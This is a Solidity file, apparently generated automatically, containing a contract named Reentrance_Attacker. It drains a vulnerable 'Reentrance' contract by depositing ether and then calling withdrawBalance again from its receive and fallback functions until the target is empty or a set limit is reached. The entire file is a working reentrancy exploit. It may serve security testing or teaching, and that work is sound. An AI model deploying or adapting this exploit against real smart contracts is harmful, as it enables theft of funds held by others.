// SPDX-License-Identifier: MIT
// Auto-generated Attacker for Reentrance
// Pattern: standard
pragma solidity ^0.8.20;

interface IReentrance {
    function addToBalance() external payable;
    function withdrawBalance() external;
    function getBalance(address) external view returns (uint256);
}

contract Reentrance_Attacker {
    IReentrance public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IReentrance(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.addToBalance{value: amount}();
    }

    function triggerAttack() external {
        target.withdrawBalance();
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.addToBalance{value: msg.value}();
        target.withdrawBalance();
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.withdrawBalance();
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.withdrawBalance();
        }
    }
}
